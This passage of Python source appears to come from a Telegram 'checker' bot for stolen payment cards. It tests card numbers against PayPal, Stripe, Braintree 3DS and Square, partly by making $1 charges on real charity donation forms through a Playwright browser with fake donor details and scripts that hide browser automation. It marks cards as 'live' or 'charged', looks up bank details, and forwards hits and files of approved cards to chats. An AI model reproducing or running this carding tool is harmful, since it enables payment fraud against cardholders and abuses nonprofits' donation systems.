            if not oid: return f"Create Order Failed: {err}" if err else "Create Order Failed"
            ats = [t for t in [self.client_token, self.access_token, self.client_id] if t]
            cj = {}
            for at in ats:
                he = {'authorization': f'Bearer {at}', 'paypal-client-metadata-id': self.client_id or '',
                      'user-agent': self.uu.random}
                da = {'payment_source': {'card': {'number': n, 'expiry': expiry, 'security_code': cvc,
                       'attributes': {'verification': {'method': 'SCA_WHEN_REQUIRED'}}}},
                      'application_context': {'vault': False}}
                try:
                    cr = self.r.post(f'https://cors.api.paypal.com/v2/checkout/orders/{oid}/confirm-payment-source',
                                     headers=he, json=da)
                    if cr.status_code == 200:
                        try: cj = cr.json()
                        except Exception: cj = {}
                        break
                except Exception: continue
            if isinstance(cj, dict):
                if 'details' in cj and len(cj['details']) > 0:
                    d = cj['details'][0]
                    issue = d.get('issue', ''); desc = d.get('description', '')
                    if issue:
                        if issue == 'ORDER_NOT_APPROVED': return "Payer cannot pay for this transaction."
                        if desc: return f"{issue}: {desc}"
                        return issue
                if 'name' in cj:
                    name = cj.get('name', '')
                    if name in PAYPAL_RESPONSES:
                        msg = cj.get('message', '')
                        return f"{name}: {msg}" if msg else name
            ar = self._approve_order(oid)
            if ar and ar.text: return self._clean_response(ar.text)
            return "DECLINED"
        except Exception as e:
            return f"Error: {e}"

async def check_card_api(card_full, gateway_url):
    async with api_semaphore:
        try:
            loop = asyncio.get_event_loop()
            def run():
                key = gateway_url or "default"
                cached = PAYPAL_SESSIONS.get(key)
                if cached and (time.time() - cached[1]) < PAYPAL_SESSION_TTL:
                    pp = cached[0]
                else:
                    pp = PayPalCommerce(target_url=gateway_url if gateway_url else 'https://www.sandiegoyokohamasistercity.org/donations/donation-form/')
                    PAYPAL_SESSIONS[key] = (pp, time.time())
                return pp.Charge(card_full)
            result_raw = await loop.run_in_executor(None, run)
            await asyncio.sleep(0.5)
            result = str(result_raw)
            rl = result.lower()
            if result.startswith("CHARGE"): return "approved", result_raw
            if "insufficient" in rl: return "live", result_raw
            if result.startswith("Error:"): result = result.replace("Error:", "").strip()
            if result and result != "DECLINED": return "declined", result
            return "declined", "Declined"
        except Exception as e:
            return "declined", f"Error: {e}"

# ==================== Stripe ====================
def check_stripe_sync(card, key_id="1"):
    session = None
    try:
        if not STRIPE_KEYS: return "No Stripe keys"
        key = STRIPE_KEYS.get(str(key_id))
        if not key: return f"Key {key_id} not found"
        pk, sk = key.get("pk", ""), key.get("sk", "")
        if not pk or not sk: return f"Key {key_id}: Invalid keys"
        parts = card.strip().split("|")
        if len(parts) != 4: return "INVALID FORMAT"
        cc, mm, yy, cvc = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
        if len(yy) == 2: yy = "20" + yy
        session = httpx.Client(timeout=30, verify=False)
        headers = {"Authorization": f"Bearer {pk}",
                   "Content-Type": "application/x-www-form-urlencoded", "User-Agent": "Mozilla/5.0"}
        data = {"card[number]": cc, "card[exp_month]": mm, "card[exp_year]": yy, "card[cvc]": cvc}
        r = session.post("https://api.stripe.com/v1/tokens", headers=headers, data=data)
        if r.status_code != 200:
            e = r.json().get("error", {})
            em, dc, ec = e.get("message", "Unknown"), e.get("decline_code", ""), e.get("code", "")
            if dc: return f"Key {key_id} | {dc}: {em}"
            if ec: return f"Key {key_id} | {ec}: {em}"
            return f"Key {key_id} | {em[:50]}"
        token_id = r.json()["id"]
        headers = {"Authorization": f"Bearer {sk}",
                   "Content-Type": "application/x-www-form-urlencoded", "User-Agent": "Mozilla/5.0"}
        data = {"amount": "100", "currency": "usd", "source": token_id, "description": "WAFA"}
        r = session.post("https://api.stripe.com/v1/charges", headers=headers, data=data)
        if r.status_code == 200:
            st = r.json().get("status", "")
            if st == "succeeded": return f"Key {key_id} | CHARGE $1"
            if st in ["pending", "processing"]: return f"Key {key_id} | LIVE"
            return f"Key {key_id} | {st}"
        e = r.json().get("error", {})
        em, dc, ec = e.get("message", "Unknown"), e.get("decline_code", ""), e.get("code", "")
        if dc: return f"Key {key_id} | {dc}: {em}"
        if ec: return f"Key {key_id} | {ec}: {em}"
        return f"Key {key_id} | {em[:50]}"
    except Exception as e:
        return f"Key {key_id} | Error: {str(e)[:50]}"
    finally:
        try:
            if session: session.close()
        except Exception: pass

# ==================== Square (GiveWP) ====================
def _load_square_url():
    if os.path.exists(SQUARE_URL_FILE):
        try:
            with open(SQUARE_URL_FILE) as f:
                u = f.read().strip()
            return u or SQUARE_DEFAULT_URL
        except Exception:
            return SQUARE_DEFAULT_URL
    return SQUARE_DEFAULT_URL

def _save_square_url(url):
    with open(SQUARE_URL_FILE, "w") as f:
        f.write(url)

class GiveWPSquareChecker:
    def __init__(self, target_url, timeout=180, headless=True, debug=False):
        self.target_url = target_url
        self.timeout = timeout
        self.headless = headless
        self.debug = debug
        self.ua = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                   "(KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36")

    def _log(self, msg):
        if self.debug: print(f"[SQ] {msg}", flush=True)

    async def _submit_async(self, card_number, exp_month, exp_year, cvv,
                             email="wafabro657@gmail.com", first_name="Brop", last_name="Wafa",
                             address1="W23 W 236th Ave", address2="Kensington Gardens",
                             city="Schneider", state="CA", zip_code="90011", amount="1"):
        if not HAS_PLAYWRIGHT:
            return {"ok": False, "status": "ERROR", "message": "playwright not installed"}

        exp_str = f"{int(exp_month):02d}/{str(exp_year)[-2:]}"
        ws_endpoint = os.environ.get("PLAYWRIGHT_WS_ENDPOINT")

        async with async_playwright() as pw:
            if ws_endpoint:
                browser = await pw.chromium.connect(ws_endpoint)
            else:
                browser = await pw.chromium.launch(headless=self.headless, args=[
                    "--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage",
                    "--disable-gpu", "--disable-software-rasterizer", "--disable-extensions",
                    "--single-process", "--no-zygote", "--disable-blink-features=AutomationControlled",
                    "--window-size=540,1170",
                ])
            try:
                ctx = await browser.new_context(
                    user_agent=self.ua, viewport={"width": 540, "height": 1170},
                    locale="en-US", timezone_id="America/New_York",
                    device_scale_factor=2, is_mobile=True, has_touch=True,
                )
                await ctx.add_init_script("""
                    Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                    Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                    Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
                    Object.defineProperty(navigator, 'hardwareConcurrency', {get: () => 8});
                    Object.defineProperty(navigator, 'deviceMemory', {get: () => 8});
                """)
                page = await ctx.new_page()
                captured = {"nonce": None}
                response_data = {"checkout_response": None}

                async def on_request(req):
                    if "pci-connect.squareup.com" in req.url and "card-nonce" in req.url:
                        try:
                            post = req.post_data
                            if post:
                                m = re.search(r'"(cnon:[^"]+)"', post)
                                if m: captured["nonce"] = m.group(1)
                        except Exception: pass

                async def on_response(resp):
                    try:
                        if "givewp-route=donate" in resp.url:
                            response_data["checkout_response"] = await resp.text()
                    except Exception: pass

                async def intercept_donate(route):
                    request = route.request
                    if "givewp-route=donate" in request.url and request.method == "POST":
                        pd = request.post_data or ""
                        mod = re.sub(r'(name="donationType"\r\n\r\n)[^\r\n]+', r'\1single', pd)
                        mod = re.sub(r'(name="subscriptionPeriod"\r\n\r\n)[^\r\n]+', r'\1one-time', mod)
                        mod = re.sub(r'(name="subscriptionFrequency"\r\n\r\n)[^\r\n]+', r'\g<1>1', mod)
                        mod = re.sub(r'(name="subscriptionInstallments"\r\n\r\n)[^\r\n]+', r'\g<1>0', mod)
                        await route.continue_(post_data=mod) if mod != pd else await route.continue_()
                    else:
                        await route.continue_()

                page.on("request", on_request)
                page.on("response", on_response)
                await ctx.route("**/*givewp-route=donate*", intercept_donate)

                await ctx.clear_cookies()
                await page.goto(self.target_url, wait_until="domcontentloaded", timeout=self.timeout * 1000)
                await page.wait_for_timeout(5000)
                await page.reload(wait_until="domcontentloaded", timeout=self.timeout * 1000)
                await page.wait_for_timeout(5000)

                give_frame = None
                for _ in range(30):
                    for f in page.frames:
                        fu = f.url or ""
                        if "givewp-route=donation-form-view" in fu and "form-id=1720" in fu:
                            give_frame = f; break
                    if give_frame: break
                    await page.wait_for_timeout(500)
                if not give_frame:
                    for f in page.frames:
                        if "givewp-route=donation-form-view" in (f.url or ""):
                            give_frame = f; break
                if not give_frame:
                    return {"ok": False, "status": "ERROR", "message": "GiveWP iframe not found"}

                # Step 0: One Time + amount
                one_time_clicked = False
                for sel in ['button:has-text("One Time")', 'label:has-text("One Time")',
                            'div[role="radio"]:has-text("One Time")', 'span:has-text("One Time")',
                            'li:has-text("One Time")', '[data-value="one-time"]', 'input[value="one-time"]']:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click(timeout=5000); one_time_clicked = True; break
                    except Exception: continue
                if not one_time_clicked:
                    try:
                        await give_frame.evaluate("""() => {
                            const all = document.querySelectorAll('*');
                            for (const el of all) {
                                const txt = (el.innerText || '').trim();
                                if (txt === 'One Time' && el.children.length === 0) { el.click(); return true; }
                            }
                            return false;
                        }""")
                    except Exception: pass
                await give_frame.wait_for_timeout(1500)

                for sel in ['input#amount-custom', 'input[placeholder*="amount" i]']:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.scroll_into_view_if_needed()
                            await loc.click(); await give_frame.wait_for_timeout(200)
                            await loc.fill(""); await give_frame.wait_for_timeout(200)
                            await loc.type(amount, delay=50)
                            await give_frame.wait_for_timeout(500); break
                    except Exception: continue
                await give_frame.wait_for_timeout(1500)

                for sel in ['button[type="submit"]:has-text("Donate now")',
                            'button:has-text("Donate now")', 'button[type="submit"]']:
                    try:
                        btn = give_frame.locator(sel).first
                        if await btn.count() > 0 and await btn.is_enabled():
                            await btn.click(timeout=10000); break
                    except Exception: continue

                for i in range(20):
                    await give_frame.wait_for_timeout(1000)
                    try:
                        v = await give_frame.evaluate("""() => {
                            const steps = document.querySelectorAll('.givewp-donation-form__step');
                            for (const s of steps) {
                                if (s.className.includes('--visible') && !s.className.includes('--start')) {
                                    if (s.querySelector('input[name="firstName"]')) return true;
                                }
                            }
                            return false;
                        }""")
                        if v: break
                    except Exception: pass

                # Step 1
                for sel, val in [('input[name="firstName"]', first_name),
                                 ('input[name="lastName"]', last_name),
                                 ('input[name="email"]', email)]:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click(); await give_frame.wait_for_timeout(100)
                            await loc.fill(""); await loc.type(val, delay=30)
                    except Exception: pass
                await give_frame.wait_for_timeout(1500)
                for sel in ['button[type="submit"]:has-text("Continue")',
                            'button:has-text("Continue")', 'button[type="submit"]']:
                    try:
                        btn = give_frame.locator(sel).first
                        if await btn.count() > 0 and await btn.is_enabled():
                            await btn.click(timeout=10000); break
                    except Exception: continue

                for i in range(20):
                    await give_frame.wait_for_timeout(1000)
                    try:
                        v = await give_frame.evaluate("""() => {
                            const steps = document.querySelectorAll('.givewp-donation-form__step');
                            for (const s of steps) {
                                if (s.className.includes('--visible')) {
                                    if (s.querySelector('input[name="address1"]')) return true;
                                }
                            }
                            return false;
                        }""")
                        if v: break
                    except Exception: pass
                await give_frame.wait_for_timeout(2000)

                # Step 2
                try: await give_frame.select_option('select[name="country"]', "US", timeout=5000)
                except Exception: pass
                await give_frame.wait_for_timeout(2000)
                for sel, val in [('input[name="address1"]', address1),
                                 ('input[name="address2"]', address2),
                                 ('input[name="city"]', city),
                                 ('input[name="zip"]', zip_code)]:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click(); await give_frame.wait_for_timeout(100)
                            await loc.fill(""); await loc.type(val, delay=30)
                    except Exception: pass
                for sel in ['select[name="state"]', 'select[autocomplete="address-level1"]']:
                    try:
                        s = give_frame.locator(sel).first
                        if await s.count() > 0:
                            await s.select_option(state, timeout=5000); break
                    except Exception: continue
                await give_frame.wait_for_timeout(1000)
                try: await give_frame.check('input#square', timeout=5000)
                except Exception: pass
                await give_frame.wait_for_timeout(3000)

                card_frame = None
                for _ in range(30):
                    for f in give_frame.child_frames:
                        if "single-card-" in (f.name or "") or "single-card-element" in (f.url or ""):
                            card_frame = f; break
                    if card_frame: break
                    await give_frame.wait_for_timeout(500)
                if not card_frame:
                    return {"ok": False, "status": "ERROR", "message": "card iframe not found"}

                async def type_card(selectors, value):
                    for sel in selectors:
                        try:
                            loc = card_frame.locator(sel).first
                            if await loc.count() > 0:
                                await loc.click(); await card_frame.wait_for_timeout(300)
                                await page.keyboard.press("Control+A")
                                await page.keyboard.press("Delete")
                                await card_frame.wait_for_timeout(200)
                                await page.keyboard.type(value, delay=100)
                                await card_frame.wait_for_timeout(300)
                                await page.keyboard.press("Tab")
                                await card_frame.wait_for_timeout(800)
                                return True
                        except Exception: continue
                    return False

                await type_card(['#cardNumber', 'input[name="cardNumber"]'], card_number)
                await type_card(['#expirationDate', 'input[name="expirationDate"]'], exp_str)
                await type_card(['#cvv', 'input[name="cvv"]'], cvv)

                await card_frame.wait_for_timeout(1000)
                for sel in ['#postalCode', 'input[name="postalCode"]', 'input[name="postal_code"]',
                            'input[autocomplete="postal-code"]', 'input[placeholder*="postal" i]',
                            'input[placeholder*="zip" i]', 'input[id*="postal" i]', 'input[id*="zip" i]']:
                    try:
                        loc = card_frame.locator(sel).first
                        if await loc.count() > 0 and await loc.is_visible():
                            await loc.click(); await card_frame.wait_for_timeout(300)
                            await page.keyboard.type(zip_code, delay=100)
                            await card_frame.wait_for_timeout(300)
                            await page.keyboard.press("Tab"); break
                    except Exception: continue

                for i in range(20):
                    await give_frame.wait_for_timeout(1000)
                    if captured["nonce"]: break
                    try:
                        val = await give_frame.evaluate("""() => {
                            const inputs = document.querySelectorAll('input');
                            for (const inp of inputs) {
                                if (inp.name && inp.name.includes('square-card-nonce') && inp.value) return inp.value;
                            }
                            return null;
                        }""")
                        if val: captured["nonce"] = val; break
                    except Exception: pass
                await give_frame.wait_for_timeout(1000)

                submitted = False
                for sel in ['button[type="submit"]:has-text("Donate now")',
                            'button[type="submit"]', 'button:has-text("Donate now")']:
                    try:
                        btn = give_frame.locator(sel).first
                        if await btn.count() > 0 and await btn.is_enabled():
                            await btn.click(timeout=10000); submitted = True; break
                    except Exception: continue
                if not submitted:
                    return {"ok": False, "status": "ERROR", "message": "submit button not found"}

                for i in range(60):
                    await page.wait_for_timeout(1000)
                    if response_data["checkout_response"]: break

                if response_data["checkout_response"]:
                    try:
                        j = json.loads(response_data["checkout_response"])
                        if j.get("type") == "redirect":
                            rurl = str(j.get("data", {}).get("redirectUrl", ""))
                            if "confirmation-receipt" in rurl:
                                rid = rurl.split("receipt-id=")[-1][:16] if "receipt-id=" in rurl else ""
                                return {"ok": True, "status": "CHARGE",
                                        "message": f"CHARGE 1.00$ (receipt: {rid})",
                                        "error_code": None, "nonce": captured["nonce"],
                                        "redirect_url": rurl}
                            return {"ok": False, "status": "DECLINED",
                                    "message": f"redirect (not receipt): {rurl[:100]}",
                                    "nonce": captured["nonce"]}
                        success = j.get("success", False)
                        data = j.get("data", {})
                        errs = data.get("errors", {})
                        err_inner = errs.get("errors", {})
                        if err_inner:
                            for code, msgs in err_inner.items():
                                msg = msgs[0] if isinstance(msgs, list) and msgs else str(msgs)
                                im = re.search(r"'([A-Z_]+)'", msg)
                                ic = im.group(1) if im else code
                                ic_up = str(ic).upper()
                                msg_up = str(msg).upper()
                                # LIVE — insufficient funds
                                if "INSUFFICIENT" in ic_up or "INSUFFICIENT_FUNDS" in msg_up:
                                    return {"ok": True, "status": "LIVE",
                                            "message": "INSUFFICIENT_FUNDS",
                                            "error_code": ic, "detail": msg,
                                            "nonce": captured["nonce"]}
                                return {"ok": False, "status": "DECLINED", "message": ic,
                                        "error_code": ic, "detail": msg, "nonce": captured["nonce"]}
                        return {"ok": False, "status": "DECLINED",
                                "message": str(data)[:200] or "unknown",
                                "nonce": captured["nonce"]}
                    except Exception:
                        pass
                return {"ok": False, "status": "DECLINED", "message": "no response captured",
                        "nonce": captured["nonce"]}
            finally:
                await browser.close()

    def check_card(self, ccx):
        t0 = time.time()
        if not HAS_PLAYWRIGHT:
            return {"ok": False, "status": "ERROR", "message": "playwright not installed",
                    "card": ccx, "elapsed": 0.0}
        parts = ccx.replace("/", "|").split("|")
        if len(parts) < 4:
            return {"ok": False, "status": "ERROR", "message": "invalid card format",
                    "card": ccx, "elapsed": 0.0}
        cn, em, ey, cv = (p.strip() for p in parts[:4])
        try:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            result = loop.run_until_complete(self._submit_async(cn, em, ey, cv))
            loop.close()
        except Exception as e:
            return {"ok": False, "status": "ERROR",
                    "message": f"exception: {str(e)[:150]}", "card": ccx,
                    "elapsed": round(time.time() - t0, 2)}
        result["card"] = ccx
        result["elapsed"] = round(time.time() - t0, 2)
        return result

square_semaphore = asyncio.Semaphore(2)

async def check_square_card(card_full):
    async with square_semaphore:
        loop = asyncio.get_event_loop()
        url = _load_square_url()
        def run():
            gw = GiveWPSquareChecker(url, debug=False, headless=True)
            return gw.check_card(card_full)
        return await loop.run_in_executor(None, run)

# ==================== Hit Sender ====================
async def send_hit(chat_id, hc, username, status_text, response, gateway_name):
    txt = f"""⚡ 𝗵𝗶𝘁 𝗗𝗲𝘁𝗲𝗰𝘁𝗲𝗱 #{hc} 📌
- - - - - - - - - - - - - - - - - - - - - -
⚡ 𝐔𝐬𝐞𝐫: @{username}
⚡ 𝐒𝐭𝐚𝐭𝐮𝐬: {status_text}
⚡ 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞: <code>{response}</code>
⚡ 𝐆𝐚𝐭𝐞𝐰𝐚𝐲: {gateway_name}
- - - - - - - - - - - - - - - - - - - - - -
🤖 checker v1"""
    try: await bot.send_message(HIT_CHAT_ID, premium_emoji(txt))
    except Exception: pass

# ==================== Formatters ====================
async def format_response(card_full, status, response, taken, gateway_url, gateway_num, username, user_status, mode="Single"):
    bin_number = card_full.split("|")[0][:6]
    info, bank, country = await get_bin_info(bin_number)
    if status == "approved": se, st = "🔥", "Charge"
    elif status == "live": se, st = "💵", "Insufficient Funds"
    else: se, st = "❌", "Declined"
    gi = f"\n🔗 𝐆𝐚𝐭𝐞 #{gateway_num}: <code>{gateway_url}</code>" if (gateway_url and gateway_num) else ""
    return premium_emoji(f"""💳 #PayPal [{mode}]
- - - - - - - - - - - - - - - - - - - - - -
📋 𝗖𝗖 : <code>{card_full}</code>
📌 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲 : <code>{response}</code>
{se} 𝗦𝘁𝗮𝘁𝘂𝘀 : {st}
⏱ 𝗧𝗶𝗺𝗲 : <code>{taken}s</code>
- - - - - - - - - - - - - - - - - - - - - -
📊 𝗜𝗻𝗳𝗼 : <code>{info}</code>
🏦 𝗕𝗮𝗻𝗸 : <code>{bank}</code>
🌐 𝗖𝗼𝘂𝗻𝘁𝗿𝘆 : <code>{country}</code>
👤 𝗥𝗲𝗾 𝗕𝘆 : @{username} ({user_status}){gi}
- - - - - - - - - - - - - - - - - - - - - -
🤖 checker v1""")

async def format_stripe_response(card_full, result, taken, username, user_status, mode="Single"):
    bin_number = card_full.split("|")[0][:6]
    info, bank, country = await get_bin_info(bin_number)
    ru = str(result).upper()
    if "CHARGE" in ru or "SUCCEEDED" in ru: se, st = "🔥", "Charge $1"
    elif "INSUFFICIENT" in ru: se, st = "💵", "Insufficient Funds"
    elif "LIVE" in ru: se, st = "💵", "Live"
    else: se, st = "❌", "Declined"
    return premium_emoji(f"""💳 #Stripe [{mode}]
- - - - - - - - - - - - - - - - - - - - - -
📋 𝗖𝗖 : <code>{card_full}</code>
📌 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲 : <code>{result}</code>
{se} 𝗦𝘁𝗮𝘁𝘂𝘀 : {st}
⏱ 𝗧𝗶𝗺𝗲 : <code>{taken}s</code>
- - - - - - - - - - - - - - - - - - - - - -
📊 𝗜𝗻𝗳𝗼 : <code>{info}</code>
🏦 𝗕𝗮𝗻𝗸 : <code>{bank}</code>
🌐 𝗖𝗼𝘂𝗻𝘁𝗿𝘆 : <code>{country}</code>
👤 𝗥𝗲𝗾 𝗕𝘆 : @{username} ({user_status})
- - - - - - - - - - - - - - - - - - - - - -
🤖 checker v1""")

async def format_braintree_response(card_full, result_dict, taken, username, user_status, mode="Single"):
    bin_number = card_full.split("|")[0][:6]
    info, bank, country = await get_bin_info(bin_number)
    status = result_dict.get('status', 'ERROR')
    message = result_dict.get('message', '')
    mapping = {'authenticate_successful': ('Passed', '✅'),
               'authenticate_attempt_successful': ('Passed (Attempt)', '✅'),
               'challenge_required': ('OTP', '🔐'),
               'authenticate_frictionless_failed': ('Failed', '⚠️'),
               'authenticate_rejected': ('Non VBV', '🚫'),
               'lookup_card_error': ('Not Enrolled', '⚠️')}
    if message in mapping: ds, se = mapping[message]
    elif status == 'ERROR': ds, se = 'Error', '❌'
    else: ds, se = message or 'Unknown', '❓'
    return premium_emoji(f"""💳 #brantree_3ds [{mode}]
- - - - - - - - - - - - - - - - - - - - - -
📋 𝗖𝗖 : <code>{card_full}</code>
📌 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲 : <code>{message}</code>
{se} 𝗦𝘁𝗮𝘁𝘂𝘀 : {ds}
⏱ 𝗧𝗶𝗺𝗲 : <code>{taken}s</code>
- - - - - - - - - - - - - - - - - - - - - -
📊 𝗜𝗻𝗳𝗼 : <code>{info}</code>
🏦 𝗕𝗮𝗻𝗸 : <code>{bank}</code>
🌐 𝗖𝗼𝘂𝗻𝘁𝗿𝘆 : <code>{country}</code>
👤 𝗥𝗲𝗾 𝗕𝘆 : @{username} ({user_status})
- - - - - - - - - - - - - - - - - - - - - -
🤖 checker v1""")

async def format_square_response(card_full, result, taken, username, user_status, mode="Single"):
    bin_number = card_full.split("|")[0][:6]
    info, bank, country = await get_bin_info(bin_number)
    status = result.get("status", "ERROR")
    message = result.get("message", "")
    if status == "CHARGE": se, st = "🔥", "Charge $1"
    elif status == "LIVE": se, st = "💵", "Live (Insufficient)"
    elif status == "DECLINED": se, st = "❌", "Declined"
    else: se, st = "⚠️", "Error"
    return premium_emoji(f"""💳 #Square_1$ [{mode}]
- - - - - - - - - - - - - - - - - - - - - -
📋 𝗖𝗖 : <code>{card_full}</code>
📌 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲 : <code>{message}</code>
{se} 𝗦𝘁𝗮𝘁𝘂𝘀 : {st}
⏱ 𝗧𝗶𝗺𝗲 : <code>{taken}s</code>
- - - - - - - - - - - - - - - - - - - - - -
📊 𝗜𝗻𝗳𝗼 : <code>{info}</code>
🏦 𝗕𝗮𝗻𝗸 : <code>{bank}</code>
🌐 𝗖𝗼𝘂𝗻𝘁𝗿𝘆 : <code>{country}</code>
👤 𝗥𝗲𝗾 𝗕𝘆 : @{username} ({user_status})
- - - - - - - - - - - - - - - - - - - - - -
🤖 checker v1""")

# ==================== File Processors ====================
async def process_braintree_file(file_path, chat_id, gateway_name="Braintree 3DS", username="Unknown"):
    user_id = chat_id
    stop_users[user_id] = False
    try:
        pc = oc = dc = nc = fc = ec = 0
        counter = 0
        approved_cards = []
        panel_msg = await bot.send_message(chat_id, premium_emoji("💳 Braintree 3DS Checking..."))
        loop = asyncio.get_event_loop()
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        valid_cards = []
        for line in lines:
            valid_cards.extend(extract_cards_from_text(line))
        total = len(valid_cards)
        if total == 0:
            await bot.send_message(chat_id, premium_emoji("❌ No valid cards found."))
            return
        us = get_user_status(user_id)
        for card_full in valid_cards:
            if stop_users.get(user_id):
                await bot.send_message(chat_id, premium_emoji("🛑 Stopped."))
                break
            counter += 1
            t0 = time.time()
            rd = await loop.run_in_executor(None, bt_checker.check_card, card_full)
            taken = round(time.time() - t0, 2)
            status = rd.get('status', 'ERROR')
            msg = rd.get('message', '')
            enr = rd.get('enrolled', 'N/A')
            if status == 'PASSED':
                pc += 1
                approved_cards.append(f"{card_full} | PASSED | {msg} | Enrolled: {enr}")
                await bot.send_message(chat_id, await format_braintree_response(card_full, rd, taken, username, us, "Mass"))
            elif status == 'OTP_REQUIRED':
                oc += 1
                approved_cards.append(f"{card_full} | OTP_REQUIRED | {msg} | Enrolled: {enr}")
                await bot.send_message(chat_id, await format_braintree_response(card_full, rd, taken, username, us, "Mass"))
            elif status == 'DECLINED': dc += 1
            elif status == 'NOT_ENROLLED': nc += 1
            elif status == 'FAILED': fc += 1
            else: ec += 1
            markup = kb([[{"text": "🛑 STOP", "callback_data": f"stop_mass_{user_id}"}]])
            emoji = STATUS_EMOJI.get(status, '❓')
            panel = f"""⚡ {gateway_name}
⏱ 𝐓𝐢𝐦𝐞: <code>{taken}s</code>
{emoji} 𝐑𝐞𝐬𝐮𝐥𝐭: <code>{status}: {msg[:60]}</code>
- - - - - - - - - - - - - - - -
✅ 𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝: <code>{pc + oc}</code>
🚫 𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝: <code>{dc}</code>
⚠️ 𝐍𝐨𝐭 𝐄𝐧𝐫𝐨𝐥𝐥𝐞𝐝: <code>{nc}</code>
- - - - - - - - - - - - - - - -
💳 𝐂𝐚𝐫𝐝: <code>{card_full}</code>
- - - - - - - - - - - - - - - -
📊 𝐓𝐨𝐭𝐚𝐥: <code>{counter}/{total}</code>"""
            try:
                await bot.edit_message_text(premium_emoji(panel), chat_id, panel_msg.message_id, reply_markup=markup)
            except Exception: pass
            await asyncio.sleep(1)
        await bot.send_message(chat_id, premium_emoji(f"🚀 {gateway_name} complete!\n📊 Total: {counter}\n✅ Approved: {pc + oc} (PASSED: {pc} | OTP: {oc})\n🚫 Declined: {dc}\n⚠️ Not Enrolled: {nc}"))
        if approved_cards:
            af = f"approved_{user_id}_{int(time.time())}.txt"
            with open(af, 'w', encoding='utf-8') as f:
                f.write("\n".join(approved_cards))
            with open(af, 'rb') as f:
                await bot.send_document(chat_id, f, caption=premium_emoji(f"✅ 𝐀𝐏𝐏𝐑𝐎𝐕𝐄𝐃 𝐂𝐚𝐫𝐝𝐬\n📊 Total: <code>{len(approved_cards)}</code>\n🔐 OTP: {oc} | ✅ PASSED: {pc}"))
            os.remove(af)
        try: os.remove(file_path)
        except Exception: pass
    except Exception as e:
        await bot.send_message(chat_id, premium_emoji(f"❌ Error: {e}"))

async def process_paypal_file(file_path, chat_id, gateway_name="PayPal", username="Unknown"):
    global gateway_index, hit_counter
    user_id = chat_id
    stop_users[user_id] = False
    try:
        approved = live = declined = 0
        counter = 0
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        valid_cards = []
        for line in lines:
            valid_cards.extend(extract_cards_from_text(line))
        total = len(valid_cards)
        if total == 0:
            await bot.send_message(chat_id, premium_emoji("❌ No valid cards found."))
            return
        panel_msg = await bot.send_message(chat_id, premium_emoji("🎯 Start Checking..."))
        us = get_user_status(user_id)
        for card_full in valid_cards:
            if stop_users.get(user_id):
                await bot.send_message(chat_id, premium_emoji("🛑 Stopped."))
                return
            counter += 1
            t0 = time.time()
            gnum, gurl = 0, None
            if GATEWAYS:
                gnum = ((counter - 1) % len(GATEWAYS)) + 1
                gurl = GATEWAYS[(counter - 1) % len(GATEWAYS)]
            status, response = await check_card_api(card_full, gurl)
            taken = round(time.time() - t0, 2)
            if status == "approved":
                approved += 1
                text = await format_response(card_full, status, response, taken, gurl, gnum, username, us, "Mass")
                msg = await bot.send_message(chat_id, text)
                try: await bot.pin_chat_message(chat_id, msg.message_id, disable_notification=True)
                except Exception: pass
                hit_counter += 1
                st = "🔥 Charge" if "CHARGE" in str(response).upper() else "🔥 Approved"
                await send_hit(chat_id, hit_counter, username, st, response, gateway_name)
            elif status == "live":
                live += 1
                text = await format_response(card_full, status, response, taken, gurl, gnum, username, us, "Mass")
                await bot.send_message(chat_id, text)
                hit_counter += 1
                await send_hit(chat_id, hit_counter, username, "💵 Insufficient Funds", response, gateway_name)
            else: declined += 1
            markup = kb([[{"text": "🛑 STOP", "callback_data": f"stop_mass_{user_id}"}]])
            panel = f"""⚡ {gateway_name}
🔗 𝐆𝐚𝐭𝐞 #{gnum if gnum else 'N/A'}
⏱ 𝐓𝐢𝐦𝐞: <code>{taken}s</code>
⚡ 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞: <code>{response}</code>
- - - - - - - - - - - - - - - -
🔥 𝐂𝐡𝐚𝐫𝐠𝐞: <code>{approved}</code>
💵 𝐋𝐢𝐯𝐞: <code>{live}</code>
❌ 𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝: <code>{declined}</code>
- - - - - - - - - - - - - - - -
💳 𝐂𝐚𝐫𝐝: <code>{card_full}</code>
- - - - - - - - - - - - - - - -
📊 𝐓𝐨𝐭𝐚𝐥: <code>{counter}/{total}</code>"""
            try:
                await bot.edit_message_text(premium_emoji(panel), chat_id, panel_msg.message_id, reply_markup=markup)
            except Exception: pass
            await asyncio.sleep(1)
        await bot.send_message(chat_id, premium_emoji(f"🚀 {gateway_name} complete!\n📊 Total: {counter} | 🔥 {approved} | 💵 {live} | ❌ {declined}"))
    except Exception as e:
        await bot.send_message(chat_id, premium_emoji(f"❌ Error: {e}"))

async def process_stripe_file(file_path, chat_id, gateway_name="Stripe", username="Unknown"):
    global hit_counter
    if not STRIPE_KEYS:
        await bot.send_message(chat_id, premium_emoji("❌ No Stripe keys."))
        return
    user_id = chat_id
    stop_users[user_id] = False
    try:
        approved = live = declined = 0
        counter = 0
        panel_msg = await bot.send_message(chat_id, premium_emoji("💳 Stripe Checking..."))
        loop = asyncio.get_event_loop()
